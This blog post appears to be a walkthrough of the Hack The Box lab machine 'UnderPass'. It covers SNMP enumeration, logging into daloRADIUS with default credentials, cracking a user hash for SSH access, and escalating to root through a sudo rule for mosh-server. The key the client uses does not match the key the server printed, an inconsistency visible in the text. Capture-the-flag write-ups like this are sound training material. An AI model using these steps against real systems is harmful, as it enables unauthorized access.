---
title: "Hackthebox UnderPass Walkthrough"
description: "Hackthebox UnderPass Walkthrough"
date: 2026-12-13 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,UnderPass,Walkthrough,Linux]
image :
    path : /assets/img/underpass/banner.png
---

- UnderPass is a Linux Easy Level Machine . the web root is just the apache default page , but an snmp scan on udp 161 leaks that the host is a daloRADIUS server . i find the daloRADIUS operators panel , log in with the default administrator credentials , read a radius user hash and crack it to get svcMosh ssh creds . svcMosh can run mosh-server as root , so i start a mosh session as root and connect to it to land a root shell .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/UnderPass]
└─$ nmap -sC -sV -p- 10.129.231.213 --min-rate=5000 -oN underpass.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
```

![](/assets/img/underpass/20260110221628.png)

- http was just the default apache page and directory brute forcing gave nothing , so i ran a udp scan and found snmp on 161 .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/UnderPass]
└─$ nmap -sU -p- 10.129.231.213 --min-rate=5000
PORT    STATE SERVICE
161/udp open  snmp
```

- snmp-check leaked the hostname which told me this is a daloRADIUS server .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/UnderPass]
└─$ snmp-check 10.129.231.213
  Hostname    : UnDerPass.htb is the only daloradius server in the basin!
  Contact     : steve@underpass.htb
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i browsed to the daloRADIUS path and found both a user portal and an operators login . the install docs gave the default credentials .

![](/assets/img/underpass/20260110223341.png)

![](/assets/img/underpass/20260110223450.png)

```
    Login:
		username: administrator
		password: radius
```

![](/assets/img/underpass/20260110223834.png)

- those defaults logged me into the operators panel at `mng-list-all.php` , where a radius user `svcMosh` was listed with a password hash .

![](/assets/img/underpass/20260110224423.png)

![](/assets/img/underpass/20260110224600.png)

![](/assets/img/underpass/20260110225147.png)

```
svcMosh:412DD4759978ACFCC81DEAB01B382403
```

- the hash cracked to a plain password .

![](/assets/img/underpass/20260110225223.png)

```
svcMosh:underwaterfriends
```

- those creds worked over ssh ( mind the exact casing of the username ) .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/UnderPass]
└─$ ssh svcMosh@10.129.231.213
svcMosh@underpass:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- svcMosh can run mosh-server as root without a password .

```
svcMosh@underpass:~$ sudo -l
User svcMosh may run the following commands on localhost:
    (ALL) NOPASSWD: /usr/bin/mosh-server
```

![](/assets/img/underpass/20260110225444.png)

- mosh-server prints a MOSH_KEY and a port when started . since i am starting it as root , connecting to that session with mosh-client gives me a root shell .

```
svcMosh@underpass:~$ sudo /usr/bin/mosh-server
MOSH CONNECT 60001 RcO460Je/vcdh195FdMxAg
[mosh-server detached, pid = 2137]
```

![](/assets/img/underpass/20260110230615.png)

![](/assets/img/underpass/20260110231334.png)

- i passed the key and port to mosh-client from my machine and connected straight in as root .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/UnderPass]
└─$ MOSH_KEY=wMWy0H9j/NqCQSXEHEdBAg mosh-client 10.129.231.213 60001
root@underpass:~# cat root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
